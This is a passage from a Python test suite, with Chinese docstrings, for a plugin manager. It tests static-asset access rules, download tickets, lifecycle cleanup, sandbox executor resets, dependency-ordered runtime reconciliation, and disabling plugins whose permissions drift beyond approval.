        """静态资源接口应可访问插件前端文件，缺失资源返回 404。"""
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/static/nonexistent.js')
        self.assertIn(resp.status_code, [200, 404])

    def test_get_plugin_static_requires_enabled_db_plugin(self):
        """未启用插件的静态资源应返回 404。"""
        disabled = self.create_plugin(name='disabled-static-plugin', status='disabled')
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{disabled.name}/static/app.js')
        self.assertEqual(resp.status_code, 404)

    def test_get_plugin_static_accepts_download_ticket_for_frontend_assets(self):
        """前端静态资源可通过一次性下载票据匿名访问。"""
        from src.apps.plugin.api import plugin_api

        plugin = self.create_plugin(name='asset-token-plugin', status='enabled')
        with tempfile.TemporaryDirectory() as plugins_dir:
            plugin_dir = os.path.join(plugins_dir, plugin.name, 'frontend')
            os.makedirs(plugin_dir, exist_ok=True)
            # 静态资源解析按双根发现定位插件目录，要求目录含 plugin.yaml
            with open(os.path.join(plugins_dir, plugin.name, 'plugin.yaml'), 'w', encoding='utf-8') as handle:
                handle.write(f'id: {plugin.name}\nname: {plugin.name}\nversion: 1.0.0\napi_version: 2\nsdk_version: "^3.0"\n')
            css_path = os.path.join(plugin_dir, 'asset.css')
            with open(css_path, 'w', encoding='utf-8') as handle:
                handle.write('.plugin-asset { color: red; }')

            with patch.object(plugin_api.plugin_manager, 'get_plugins_dir', return_value=plugins_dir):
                self.client.credentials()
                self.auth_client()
                ticket = self.client.post('/api/auth/download-ticket').json()['data']['ticket']
                self.client.credentials()
                resp = self.client.get(f'/api/plugins/{plugin.name}/static/asset.css?download_ticket={ticket}')

        self.assertEqual(resp.status_code, 200)
        self.assertIn(b'plugin-asset', b''.join(resp.streaming_content))

    def test_get_plugin_static_serves_vue_frontend_component(self):
        """静态接口应实时返回磁盘上的 Vue 组件内容并禁用缓存。"""
        from src.apps.plugin.api import plugin_api

        plugin = self.create_plugin(name='vue-static-plugin', status='enabled')
        with tempfile.TemporaryDirectory() as plugins_dir:
            plugin_dir = os.path.join(plugins_dir, plugin.name, 'frontend')
            os.makedirs(plugin_dir, exist_ok=True)
            # 静态资源解析按双根发现定位插件目录，要求目录含 plugin.yaml
            with open(os.path.join(plugins_dir, plugin.name, 'plugin.yaml'), 'w', encoding='utf-8') as handle:
                handle.write(f'id: {plugin.name}\nname: {plugin.name}\nversion: 1.0.0\napi_version: 2\nsdk_version: "^3.0"\n')
            component_path = os.path.join(plugin_dir, 'AgentChatDock.vue')
            with open(component_path, 'w', encoding='utf-8') as handle:
                handle.write('<template><div>Agent Chat</div></template>')

            with patch.object(plugin_api.plugin_manager, 'get_plugins_dir', return_value=plugins_dir):
                self.auth_client()
                resp = self.client.get(f'/api/plugins/{plugin.name}/static/AgentChatDock.vue')
                body = b''.join(resp.streaming_content)
                self.assertTrue(resp.closed)
                with open(component_path, 'w', encoding='utf-8') as handle:
                    handle.write('<template><div>Updated Chat</div></template>')
                updated = self.client.get(f'/api/plugins/{plugin.name}/static/AgentChatDock.vue')
                updated_body = b''.join(updated.streaming_content)
                self.assertTrue(updated.closed)

        self.assertEqual(resp.status_code, 200)
        self.assertIn(b'Agent Chat', body)
        # 插件静态资源 URL 无版本号，必须禁止浏览器启发式缓存（i18n/SFC 更新依赖重新校验）。
        self.assertEqual(resp.headers.get('Cache-Control'), 'no-cache')
        self.assertEqual(updated.status_code, 200)
        self.assertIn(b'Updated Chat', updated_body)
        self.assertNotIn(b'Agent Chat', updated_body)
        self.assertEqual(updated.headers.get('Cache-Control'), 'no-cache')

    def test_get_plugin_static_serves_typescript_frontend_helper(self):
        """静态接口应能返回 TypeScript 前端辅助文件。"""
        from src.apps.plugin.api import plugin_api

        plugin = self.create_plugin(name='ts-static-plugin', status='enabled')
        with tempfile.TemporaryDirectory() as plugins_dir:
            plugin_dir = os.path.join(plugins_dir, plugin.name, 'frontend', 'composables')
            os.makedirs(plugin_dir, exist_ok=True)
            # 静态资源解析按双根发现定位插件目录，要求目录含 plugin.yaml
            with open(os.path.join(plugins_dir, plugin.name, 'plugin.yaml'), 'w', encoding='utf-8') as handle:
                handle.write(f'id: {plugin.name}\nname: {plugin.name}\nversion: 1.0.0\napi_version: 2\nsdk_version: "^3.0"\n')
            component_path = os.path.join(plugin_dir, 'useSampleApi.ts')
            with open(component_path, 'w', encoding='utf-8') as handle:
                handle.write('export const useSampleApi = () => ({ ok: true })\n')

            with patch.object(plugin_api.plugin_manager, 'get_plugins_dir', return_value=plugins_dir):
                self.auth_client()
                resp = self.client.get(f'/api/plugins/{plugin.name}/static/composables/useSampleApi.ts')
                body = b''.join(resp.streaming_content)

        self.assertEqual(resp.status_code, 200)
        self.assertIn(b'useSampleApi', body)

    def test_get_plugin_static_rejects_access_token_query_param(self):
        """静态资源不接受 ``?token=`` 作为认证：未携带 Bearer 时中间件直接拒绝。"""
        plugin = self.create_plugin(name='asset-query-token-plugin', status='enabled')
        self.client.credentials()
        resp = self.client.get(f'/api/plugins/{plugin.name}/static/asset.css?token={self.admin_token}')
        self.assertEqual(resp.status_code, 401)
        self.assertEqual(resp.json()['code'], 'TOKEN_MISSING')


class PluginLifecycleCleanupTests(BaseTestCase):
    """插件生命周期必须执行注册的资源清理。

    验证的是 SDK 基类的通用契约（`add_cleanup` + `on_disable`/`on_unload`），
    不依赖任何具体插件目录：插件被移动或删除后这类基础能力仍需被守住。
    """

    @staticmethod
    def _make_plugin():
        """构造最小探针插件实例。"""
        from src.plugin_sdk.service import PluginService

        class _ProbePlugin(PluginService):
            """最小插件：只暴露生命周期与清理登记。"""

            def __init__(self):
                """初始化基类状态，无额外动作。"""
                super().__init__()

        return _ProbePlugin()

    def test_on_disable_runs_registered_resource_cleanup(self):
        """插件禁用时应执行已登记的资源清理回调。"""
        plugin = self._make_plugin()
        cleanup = MagicMock()
        plugin.add_cleanup(cleanup)

        plugin.on_disable()

        cleanup.assert_called_once_with()

    def test_on_unload_runs_registered_resource_cleanup(self):
        """插件卸载时应执行已登记的资源清理回调。"""
        plugin = self._make_plugin()
        cleanup = MagicMock()
        plugin.add_cleanup(cleanup)

        plugin.on_unload()

        cleanup.assert_called_once_with()

    def test_cleanup_is_idempotent(self):
        """重复触发清理不能重复执行回调：禁用后再卸载是常见路径。"""
        plugin = self._make_plugin()
        cleanup = MagicMock()
        plugin.add_cleanup(cleanup)

        plugin.on_disable()
        plugin.on_unload()

        cleanup.assert_called_once_with()


class PluginDynamicDatabaseFieldTests(BaseTestCase):
    """插件动态数据库字段定义测试。"""

    def test_datetime_field_supports_auto_now(self):
        """datetime 字段应支持 auto_now 属性。"""
        from src.apps.plugin.core.database import _field_from_definition
        from django.db import models

        field = _field_from_definition('updated_at', {
            'type': 'datetime',
            'auto_now': True,
        })

        self.assertIsInstance(field, models.DateTimeField)
        self.assertTrue(field.auto_now)


class PluginManagerTests(BaseTestCase):
    """PluginManager 行为测试：单例、属性、清单同步、运行时对账与缓存边界。"""

    def setUp(self):
        """重置单例并构造独立的 PluginManager 实例。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.core.manager import PluginManager
        self.manager = PluginManager()
        self.enterContext(patch("src.apps.plugin.core.manager.plugin_manager", self.manager))

    def tearDown(self):
        """测试后重置单例，避免污染其他用例。"""
        super().tearDown()
        _reset_singletons()

    def _make_plugin_instance(self, plugin_id='test-plugin', perms=None):
        """构造带 mock 上下文与权限的运行时插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.plugin_id = plugin_id
        mock_plugin.version = '1.0.0'
        mock_plugin.author = 'tester'
        mock_plugin.description = 'desc'
        ctx = MagicMock()
        ctx.permissions = perms or []
        ctx.sandbox_disabled = False
        ctx.plugin_dir = '/tmp/test-plugin'
        ctx.has_permission.return_value = True
        mock_plugin.context = ctx
        return mock_plugin

    def test_singleton(self):
        """重复构造应返回同一单例实例。"""
        from src.apps.plugin.core.manager import PluginManager
        m2 = PluginManager()
        self.assertIs(self.manager, m2)

    def test_sandbox_reset_keeps_instance_and_rebuilds_shutdown_executor(self):
        """reset() 后仍持有旧引用的调用方可以直接继续提交任务。"""
        from src.apps.plugin.core.sandbox import PluginSandbox

        sandbox = PluginSandbox()
        old_executor = sandbox._sync_executor

        PluginSandbox.reset()

        # 长生命周期持有者（如模块级 plugin_manager）保留同一对象引用。
        self.assertIs(PluginSandbox(), sandbox)
        self.assertIsNot(sandbox._sync_executor, old_executor)
        future = sandbox._ensure_sync_executor().submit(lambda: 'rebuilt')
        self.assertEqual(future.result(timeout=10), 'rebuilt')

    def test_sandbox_ensure_executor_recovers_after_external_shutdown(self):
        """执行器被外部关闭后，ensure 应重建而不是继续抛 shutdown 错误。"""
        from src.apps.plugin.core.sandbox import PluginSandbox

        sandbox = PluginSandbox()
        sandbox._ensure_sync_executor().shutdown(wait=True)

        rebuilt = sandbox._ensure_sync_executor()
        future = rebuilt.submit(lambda: 'alive')
        self.assertEqual(future.result(timeout=10), 'alive')

    def test_sandbox_reset_preserves_inflight_slot_accounting(self):
        """reset() 不得凭空补满槽位：在途任务仍占用并发额度。

        信号量容量是「工作线程 + 排队深度」，reset 必须复用同一个信号量对象，
        否则旧池在途任务与新池新任务会同时运行，实际并发峰值超出上限。
        """
        import threading

        from src.apps.plugin.core.sandbox import PluginSandbox

        sandbox = PluginSandbox()
        slots = sandbox._sync_execution_slots
        areas = {'idle': slots._value}
        started = threading.Event()
        release = threading.Event()

        def long_task():
            """占住并发槽位的长任务桩。"""
            started.set()
            release.wait(10)
            return 'done'

        results = {}
        worker = threading.Thread(
            target=lambda: results.__setitem__(
                'value', sandbox.execute_safe('probe-reset-slots', long_task),
            ),
        )
        try:
            worker.start()
            self.assertTrue(started.wait(5))
            areas['inflight'] = slots._value

            PluginSandbox.reset()
            # reset 只替换执行器，信号量对象与剩余额度保持不变。
            self.assertIs(sandbox._sync_execution_slots, slots)
            areas['after_reset'] = sandbox._sync_execution_slots._value
        finally:
            release.set()
            worker.join(10)

        areas['after_finish'] = slots._value
        self.assertEqual(results.get('value'), 'done')
        self.assertEqual(areas['inflight'], areas['idle'] - 1)
        self.assertEqual(areas['after_reset'], areas['idle'] - 1)
        self.assertEqual(areas['after_finish'], areas['idle'])

    def test_reset_creates_new_instance(self):
        """reset() 之后应构造全新实例。"""
        from src.apps.plugin.core.manager import PluginManager
        PluginManager.reset()
        m2 = PluginManager()
        self.assertIsNot(self.manager, m2)

    def test_properties(self):
        """管理器应暴露 event_bus、registry 与 sandbox 属性。"""
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry
        from src.apps.plugin.core.sandbox import PluginSandbox
        self.assertIsInstance(self.manager.event_bus, EventBus)
        self.assertIsInstance(self.manager.registry, PluginRegistry)
        self.assertIsInstance(self.manager.sandbox, PluginSandbox)

    def test_sync_plugin_manifests_does_not_load_plugin_runtime(self):
        """清单同步只写库与同步记录，不得加载插件运行时。"""
        manifest = {
            'id': 'manifest-only-plugin',
            'name': 'Manifest Only',
            'version': '1.0.0',
            'permissions': [],
        }
        self.manager.get_plugins_dir = MagicMock(return_value='/tmp/plugins')
        self.manager.get_builtin_plugins_dirs = MagicMock(return_value=[])
        self.manager._loader.discover_plugin_dirs = MagicMock(
            return_value=['/tmp/plugins/manifest-only-plugin']
        )
        self.manager._loader.load_manifest = MagicMock(return_value=manifest)
        self.manager._sync_manifest_to_db = MagicMock()
        self.manager._loader.load_plugin = MagicMock()

        with patch('src.apps.plugin.core.manager.os.path.isdir', return_value=True):
            result = self.manager.sync_plugin_manifests()

        self.assertEqual(result, ['manifest-only-plugin'])
        self.manager._sync_manifest_to_db.assert_called_once_with(
            manifest,
            'manifest-only-plugin',
            sandbox_disabled=False,
            is_builtin=False,
        )
        self.manager._loader.load_plugin.assert_not_called()

    def test_get_plugin_info_not_loaded(self):
        """未加载的插件应返回 None。"""
        self.manager._loader.get_loaded_plugin = MagicMock(return_value=None)
        self.assertIsNone(self.manager.get_plugin_info('nonexistent'))

    def test_get_plugin_info_loaded(self):
        """已加载插件信息应包含 manifest 字段与配置入口。"""
        manifest = {
            'id': 'p1', 'name': 'P1', 'version': '1.0', 'author': 'a',
            'description': 'd', 'permissions': [], 'events': [],
            'node_actions': [], 'frontend': [], 'config_entry': {'entry': 'Config.vue'}, 'disable_sandbox': False,
        }
        self.manager._loader.get_loaded_plugin = MagicMock(
            return_value={'instance': MagicMock(), 'manifest': manifest, 'dir': '/tmp'}
        )
        info = self.manager.get_plugin_info('p1')
        self.assertIsNotNone(info)
        self.assertEqual(info['id'], 'p1')
        self.assertEqual(info['name'], 'P1')
        self.assertEqual(info['config_entry'], {'entry': 'Config.vue'})

    def test_get_all_plugin_info_empty(self):
        """无已加载插件时应返回空列表且不触发刷新。"""
        self.manager.refresh_plugin_records = MagicMock()
        self.manager._loader.get_all_loaded_plugins = MagicMock(return_value={})
        result = self.manager.get_all_plugin_info()
        self.assertEqual(result, [])
        self.manager.refresh_plugin_records.assert_not_called()

    def test_get_all_plugin_info_refreshes_only_when_requested(self):
        """仅在显式传入 refresh=True 时才刷新插件记录。"""
        self.manager.refresh_plugin_records = MagicMock()
        self.manager._loader.get_all_loaded_plugins = MagicMock(return_value={})

        result = self.manager.get_all_plugin_info(refresh=True)

        self.assertEqual(result, [])
        self.manager.refresh_plugin_records.assert_called_once_with()

    def test_plugin_detail_does_not_scan_or_rewrite_manifests(self):
        """首次与重复 GET 详情都只读当前持久状态；不触发全局清单同步。"""
        self.manager.refresh_plugin_records = MagicMock()
        self.manager.get_plugin_info = MagicMock(return_value=None)
        self.create_plugin(
            name='detail-plugin', status='disabled',
            manifest={'id': 'detail-plugin', 'name': 'Detail', 'version': '1.0.0', 'dependencies': []},
        )

        first = self.manager.get_plugin_detail_info('detail-plugin')
        second = self.manager.get_plugin_detail_info('detail-plugin')

        self.assertEqual(first['id'], 'detail-plugin')
        self.assertEqual(second['id'], 'detail-plugin')
        self.assertEqual(first['desired_status'], 'disabled')
        self.assertEqual(second['desired_status'], 'disabled')
        self.manager.refresh_plugin_records.assert_not_called()

    def test_get_all_plugin_info_multiple(self):
        """存在多个已加载插件时应全部返回。"""
        self.manager.refresh_plugin_records = MagicMock()
        manifest = {
            'id': 'p1', 'name': 'P1', 'version': '1.0', 'author': '',
            'description': '', 'permissions': [], 'events': [],
            'node_actions': [], 'frontend': [], 'disable_sandbox': False,
        }
        self.manager._loader.get_all_loaded_plugins = MagicMock(return_value={'p1': {}})
        self.manager._loader.get_loaded_plugin = MagicMock(
            return_value={'instance': MagicMock(), 'manifest': manifest, 'dir': '/tmp'}
        )
        result = self.manager.get_all_plugin_info()
        self.assertEqual(len(result), 1)

    def test_enabled_plugin_not_loaded_reports_runtime_error_without_db_status_error(self):
        """已启用但运行时缺失的插件应报告运行时错误，且不改写数据库状态。"""
        self.create_plugin(
            name='missing-runtime',
            status='enabled',
            error_message='boom',
            manifest={
                'id': 'missing-runtime',
                'name': 'Missing Runtime',
                'version': '1.0.0',
                'permissions': [],
            },
        )
        self.manager.refresh_plugin_records = MagicMock()
        self.manager._loader.get_all_loaded_plugins = MagicMock(return_value={})
        self.manager._loader.get_loaded_plugin = MagicMock(return_value=None)
        self.manager._registry.get_plugin = MagicMock(return_value=None)

        result = self.manager.get_all_plugin_info()
        plugin = next(item for item in result if item['id'] == 'missing-runtime')

        self.assertEqual(plugin['status'], 'error')
        self.assertEqual(plugin['desired_status'], 'enabled')
        self.assertEqual(plugin['runtime_status'], 'error')
        self.assertFalse(plugin['loaded'])
        self.assertEqual(plugin['error_message'], 'boom')
        self.assertEqual(Plugin.objects.get(name='missing-runtime').status, 'enabled')

    def test_reconcile_runtime_state_loads_missing_plugins_in_dependency_order(self) -> None:
        """其他宿主进程必须按依赖拓扑恢复数据库中已启用的缺失运行时。"""
        from unittest.mock import call

        self.create_plugin(
            name='provider-core',
            status='enabled',
            directory_name='provider-core',
            manifest={
                'id': 'provider-core',
                'name': 'Provider Core',
                'version': '1.0.0',
                'permissions': [],
            },
        )
        self.create_plugin(
            name='dependent-worker',
            status='enabled',
            directory_name='dependent-worker',
            manifest={
                'id': 'dependent-worker',
                'name': 'Dependent Worker',
                'version': '1.0.0',
                'permissions': [],
                'dependencies': [{'id': 'provider-core'}],
            },
        )
        self.manager._registry.get_all_plugins = MagicMock(return_value={})
        self.manager.enable_plugin = MagicMock()

        result = self.manager.reconcile_runtime_state()

        self.assertEqual(result, {
            'loaded': ['provider-core', 'dependent-worker'],
            'unloaded': [],
        })
        self.manager.enable_plugin.assert_has_calls([
            call(
                'provider-core',
                confirm_sandbox_disable=False,
                _restore_dependents=False,
            ),
            call(
                'dependent-worker',
                confirm_sandbox_disable=False,
                _restore_dependents=False,
            ),
        ])

    def test_reconcile_runtime_state_unloads_disabled_runtime_locally(self) -> None:
        """数据库已禁用时应清理当前进程运行时，且不得再次改写期望状态。"""
        self.create_plugin(
            name='disabled-runtime',
            status='disabled',
            directory_name='disabled-runtime',
            manifest={
                'id': 'disabled-runtime',
                'name': 'Disabled Runtime',
                'version': '1.0.0',
                'permissions': [],
            },
        )
        runtime_plugin = self._make_plugin_instance('disabled-runtime')
        self.manager._registry.get_all_plugins = MagicMock(
            return_value={'disabled-runtime': runtime_plugin},
        )
        self.manager._unload_runtime_plugin = MagicMock()

        result = self.manager.reconcile_runtime_state()

        self.assertEqual(result, {
            'loaded': [],
            'unloaded': ['disabled-runtime'],
        })
        self.manager._unload_runtime_plugin.assert_called_once_with('disabled-runtime')

    def test_reconcile_runtime_state_skips_plugin_with_disabled_dependency(self) -> None:
        """依赖未启用的期望运行时应等待，不应在每轮对账中重复加载失败。"""
        self.create_plugin(
            name='provider-core',
            status='disabled',
            directory_name='provider-core',
            manifest={
                'id': 'provider-core',
                'name': 'Provider Core',
                'version': '1.0.0',
                'permissions': [],
            },
        )
        self.create_plugin(
            name='dependent-worker',
            status='enabled',
            directory_name='dependent-worker',
            manifest={
                'id': 'dependent-worker',
                'name': 'Dependent Worker',
                'version': '1.0.0',
                'permissions': [],
                'dependencies': [{'id': 'provider-core'}],
            },
        )
        self.manager._registry.get_all_plugins = MagicMock(return_value={})
        self.manager.enable_plugin = MagicMock()

        result = self.manager.reconcile_runtime_state()

        self.assertEqual(result, {'loaded': [], 'unloaded': []})
        self.manager.enable_plugin.assert_not_called()

    def test_reconcile_runtime_state_waits_for_active_lifecycle_operation(self) -> None:
        """运行时对账不得与同进程的启停操作并发修改插件注册表。"""
        from concurrent.futures import ThreadPoolExecutor

        lifecycle_lock = threading.RLock()
        self.manager._lifecycle_lock = lifecycle_lock
        lifecycle_lock.acquire()
        try:
            with patch('src.apps.plugin.models.Plugin') as mock_plugin_model:
                mock_plugin_model.objects.only.return_value.order_by.return_value = []
                with ThreadPoolExecutor(max_workers=1) as executor:
                    future = executor.submit(self.manager.reconcile_runtime_state)
                    threading.Event().wait(0.1)
                    completed_while_locked = future.done()
                    lifecycle_lock.release()
                    result = future.result(timeout=2)
        finally:
            try:
                lifecycle_lock.release()
            except RuntimeError:
                pass

        self.assertFalse(completed_while_locked)
        self.assertEqual(result, {'loaded': [], 'unloaded': []})

    def test_enable_plugin_waits_for_active_lifecycle_operation(self) -> None:
        """启用插件必须与热重载对账串行，避免同一插件重复加载。"""
        from concurrent.futures import ThreadPoolExecutor

        lifecycle_lock = threading.RLock()
        self.manager._lifecycle_lock = lifecycle_lock
        enabled = threading.Event()
        runtime_plugin = self._make_plugin_instance('serial-plugin')
        runtime_plugin.context.sandbox_disabled = True
        runtime_plugin.on_enable.side_effect = enabled.set
        manifest = {
            'id': 'serial-plugin',
            'name': 'Serial Plugin',
            'version': '1.0.0',
            'permissions': [],
        }
        db_plugin = MagicMock(
            sandbox_disabled=False,
            sandbox_confirmed=True,
            manifest=manifest,
            permissions=[],
        )
        self.manager._get_manifest_for_plugin = MagicMock(
            return_value=(manifest, 'serial-plugin', '/tmp/serial-plugin'),
        )
        self.manager._sync_manifest_to_db = MagicMock(return_value=db_plugin)
        self.manager._get_dependency_enable_plan = MagicMock(return_value=[])
        self.manager._assert_dependencies_enabled = MagicMock()
        self.manager._ensure_required_dependencies_loaded = MagicMock()
        self.manager._assert_agreements_accepted = MagicMock()
        self.manager._assert_permissions_approved = MagicMock()
        self.manager._registry.get_plugin = MagicMock(return_value=runtime_plugin)
        self.manager._update_plugin_status = MagicMock()
        self.manager._clear_plugin_error = MagicMock()
        self.manager._restore_enabled_dependents = MagicMock()

        lifecycle_lock.acquire()
        try:
            with patch('src.apps.plugin.models.Plugin') as mock_plugin_model:
                mock_plugin_model.objects.filter.return_value.first.return_value = db_plugin
                with ThreadPoolExecutor(max_workers=1) as executor:
                    future = executor.submit(self.manager.enable_plugin, 'serial-plugin')
                    completed_while_locked = enabled.wait(0.1)
                    lifecycle_lock.release()
                    future.result(timeout=2)
        finally:
            try:
                lifecycle_lock.release()
            except RuntimeError:
                pass

        self.assertFalse(completed_while_locked)
        self.assertTrue(enabled.is_set())

    def test_disabled_plugin_keeps_last_error_as_history_only(self):
        """禁用插件的历史错误只保留在 last_error_message。"""
        self.create_plugin(
            name='disabled-history',
            status='disabled',
            error_message='old failure',
            manifest={
                'id': 'disabled-history',
                'name': 'Disabled History',
                'version': '1.0.0',
                'permissions': [],
            },
        )
        self.manager.refresh_plugin_records = MagicMock()
        self.manager._loader.get_all_loaded_plugins = MagicMock(return_value={})
        self.manager._loader.get_loaded_plugin = MagicMock(return_value=None)
        self.manager._registry.get_plugin = MagicMock(return_value=None)

        result = self.manager.get_all_plugin_info()
        plugin = next(item for item in result if item['id'] == 'disabled-history')

        self.assertEqual(plugin['status'], 'disabled')
        self.assertEqual(plugin['desired_status'], 'disabled')
        self.assertEqual(plugin['runtime_status'], 'disabled')
        self.assertEqual(plugin['error_message'], '')
        self.assertEqual(plugin['last_error_message'], 'old failure')

    def test_runtime_and_uninstall_caches_are_bounded(self):
        """运行时错误与卸载缓存应有界并逐出最旧条目。"""
        from src.apps.plugin.core.manager import MAX_RUNTIME_CACHE_ENTRIES, MAX_UNINSTALL_CACHE_KEYS

        for index in range(MAX_RUNTIME_CACHE_ENTRIES + 5):
            self.manager._set_runtime_error(f'plugin-{index}', 'boom')
            self.manager._cache_runtime_capabilities(f'plugin-{index}', object())
        for index in range(MAX_UNINSTALL_CACHE_KEYS + 5):
            self.manager._remember_uninstall_cache_key(f'plugin_uninstall_plugin-{index}')

        self.assertLessEqual(len(self.manager._runtime_errors), MAX_RUNTIME_CACHE_ENTRIES)
        self.assertLessEqual(len(self.manager._runtime_capabilities), MAX_RUNTIME_CACHE_ENTRIES)
        self.assertLessEqual(len(self.manager._uninstall_cache_keys), MAX_UNINSTALL_CACHE_KEYS)
        self.assertNotIn('plugin-0', self.manager._runtime_errors)
        self.assertNotIn('plugin_uninstall_plugin-0', self.manager._uninstall_cache_keys)

    def test_singletons_are_thread_safe(self):
        """并发构造下各单例工厂仍返回唯一实例。"""
        from concurrent.futures import ThreadPoolExecutor
        from src.apps.plugin.core.manager import PluginManager
        from src.apps.plugin.core.sandbox import PluginSandbox
        from src.apps.plugin.core.venv_manager import PluginVenvManager
        from src.apps.plugin.core.realtime_stream_adapter import RealtimeStreamPortAdapter

        def assert_single_instance(factory, reset):
            """断言工厂在并发调用下返回同一实例。"""
            reset()
            with ThreadPoolExecutor(max_workers=16) as executor:
                instance_ids = set(executor.map(lambda _: id(factory()), range(64)))
            self.assertEqual(len(instance_ids), 1)

        assert_single_instance(PluginManager, PluginManager.reset)
        assert_single_instance(PluginSandbox, PluginSandbox.reset)
        assert_single_instance(PluginVenvManager, PluginVenvManager.reset)
        assert_single_instance(RealtimeStreamPortAdapter, RealtimeStreamPortAdapter.reset)

    def test_sync_runtime_permissions_refreshes_loaded_context_after_approval(self):
        """权限审批通过后，已加载插件的运行时上下文应同步刷新。"""
        from src.apps.plugin.core.registry import PluginRegistry
        from src.apps.plugin.base import PluginContext
        from src.apps.plugin.core.event_bus import EventBus

        plugin = self.create_plugin(
            name='loaded-permission',
            status='enabled',
            approved_permissions=['plugin.hook', 'plugin.hook:captcha-traditional.verify'],
            manifest={
                'id': 'loaded-permission',
                'name': 'Loaded Permission',
                'version': '1.0.0',
                'permissions': perm_decls(
                    'plugin.hook',
                    'plugin.hook:captcha-traditional.verify',
                ),
            },
        )
        registry = PluginRegistry()
        context = PluginContext(
            plugin_id=plugin.name,
            event_bus=EventBus(),
            registry=registry,
            permissions=['plugin.hook'],
            plugin_dir='/tmp/loaded-permission',
        )
        registry.register_plugin(self._make_plugin_instance(plugin.name), context)
        self.manager._registry = registry

        permissions = self.manager.sync_runtime_permissions(plugin.name)

        self.assertIn('plugin.hook:captcha-traditional.verify', permissions)
        self.assertTrue(context.has_permission('plugin.hook:captcha-traditional.verify'))

    def test_sync_manifest_to_db_disables_enabled_plugin_when_required_permission_missing(self):
        """清单漂移出未审批权限时，已启用插件应被禁用并通知节点卸载。"""
        old_manifest = {
            'id': 'permission-drift',
            'name': 'Permission Drift',
            'version': '1.0.0',
            'permissions': perm_decls('node.info'),
            'disable_sandbox': True,
        }
        plugin = self.create_plugin(
            name='permission-drift',
            status='enabled',
            permissions=['node.info'],
            approved_permissions=['node.info'],
            manifest=old_manifest,
            sandbox_disabled=True,
        )
        runtime_plugin = self._make_plugin_instance(plugin.name, ['node.info'])
        runtime_plugin.context.sandbox_disabled = True
        self.manager._registry.register_plugin(runtime_plugin, runtime_plugin.context)
        self.manager._loader._loaded_plugins[plugin.name] = {
            'instance': runtime_plugin,
            'manifest': old_manifest,
            'dir': '/tmp/permission-drift',
        }
        self.manager._notify_nodes_plugin_uninstall = MagicMock()

        new_manifest = {
            **old_manifest,
            'version': '1.1.0',
            'permissions': perm_decls('node.info', 'network.access'),
        }

        self.manager._sync_manifest_to_db(new_manifest, plugin.name, sandbox_disabled=True)

        plugin.refresh_from_db()
        self.assertEqual(plugin.status, 'disabled')
        self.assertIn('network.access', plugin.error_message)
        self.assertIsNone(self.manager._registry.get_plugin(plugin.name))
        self.assertIsNone(self.manager._loader.get_loaded_plugin(plugin.name))
        self.manager._notify_nodes_plugin_uninstall.assert_called_once_with(plugin.name)

    @patch('src.apps.plugin.core.manager.PluginManager._restore_enabled_dependents')
    @patch('src.apps.plugin.core.manager.PluginManager._register_dynamic_urls')
    @patch('src.apps.plugin.core.manager.PluginManager._sync_plugin_to_db')
    def test_enable_plugin_already_loaded(self, mock_sync, mock_urls, mock_restore):
        """已加载插件再次启用应仅调用 on_enable 并恢复依赖。"""
        mock_plugin = self._make_plugin_instance('p1')
        mock_plugin.context.permissions = ['node.info']
        mock_plugin.on_enable.side_effect = lambda: self.assertTrue(self.manager.runtime_transitioning("p1"))
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        self.manager._loader.get_loaded_plugin = MagicMock(return_value={'manifest': {}})
        with patch('src.apps.plugin.models.Plugin') as MockModel:
            mock_db = MagicMock()
            mock_db.sandbox_disabled = False
            mock_db.sandbox_confirmed = False
            mock_db.permissions = ['node.info']
            mock_db.approved_permissions = ['node.info']
            mock_db.manifest = {
                'id': 'p1',
                'name': 'P1',
                'version': '1.0.0',
                'permissions': perm_decls('node.info'),
            }
            MockModel.objects.filter.return_value.first.return_value = mock_db
            self.manager.enable_plugin('p1')
        mock_plugin.on_enable.assert_called_once()
        self.assertFalse(self.manager.runtime_transitioning("p1"))
        mock_restore.assert_called_once_with('p1', confirm_sandbox_disable=False)

    def test_restore_enabled_dependents_uses_topological_order(self) -> None:
        """依赖恢复后，运行时缺失的已启用依赖者必须按拓扑顺序重载。"""
        from unittest.mock import call

        self.create_plugin(
            name='provider-core',
            status='enabled',
            manifest={
                'id': 'provider-core',
                'name': 'Provider Core',
                'version': '1.0.0',
                'permissions': [],
            },
        )
        self.create_plugin(
            name='runner-extension',
            status='enabled',
            manifest={
                'id': 'runner-extension',
                'name': 'Runner Extension',
                'version': '1.0.0',
                'permissions': [],
                'dependencies': [{'id': 'provider-core'}],
            },
        )
        self.create_plugin(
            name='scheduler-extension',
            status='enabled',
            manifest={
                'id': 'scheduler-extension',
                'name': 'Scheduler Extension',
                'version': '1.0.0',
                'permissions': [],
                'dependencies': [{'id': 'runner-extension'}],
            },
        )
        self.manager._registry.get_plugin = MagicMock(return_value=None)
        self.manager.enable_plugin = MagicMock()

        restored = self.manager._restore_enabled_dependents(
            'provider-core',
            confirm_sandbox_disable=False,
        )

        self.assertEqual(restored, ['runner-extension', 'scheduler-extension'])
        self.manager.enable_plugin.assert_has_calls([
            call(
                'runner-extension',
                confirm_sandbox_disable=False,
                _restore_dependents=False,
            ),
            call(
                'scheduler-extension',
                confirm_sandbox_disable=False,
                _restore_dependents=False,
            ),
        ])

    @patch('src.apps.plugin.core.manager.PluginManager._register_dynamic_urls')
    @patch('src.apps.plugin.core.manager.PluginManager._sync_plugin_to_db')
    def test_enable_plugin_sandbox_disabled(self, mock_sync, mock_urls):
        """声明禁用沙箱且已确认的插件，启用时应正常加载。"""
        mock_plugin = self._make_plugin_instance('p1')
        mock_plugin.context.sandbox_disabled = True
        mock_plugin.context.permissions = ['node.info']
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        self.manager._loader.get_loaded_plugin = MagicMock(return_value={'manifest': {}})
        with patch('src.apps.plugin.models.Plugin') as MockModel:
            mock_db = MagicMock()
            mock_db.sandbox_disabled = True
            mock_db.sandbox_confirmed = True
            mock_db.permissions = ['node.info']
            mock_db.approved_permissions = ['node.info']
            mock_db.manifest = {
                'id': 'p1',
                'name': 'P1',
                'version': '1.0.0',
                'permissions': perm_decls('node.info'),
            }
            MockModel.objects.filter.return_value.first.return_value = mock_db
            self.manager.enable_plugin('p1')
        mock_plugin.on_enable.assert_called_once()

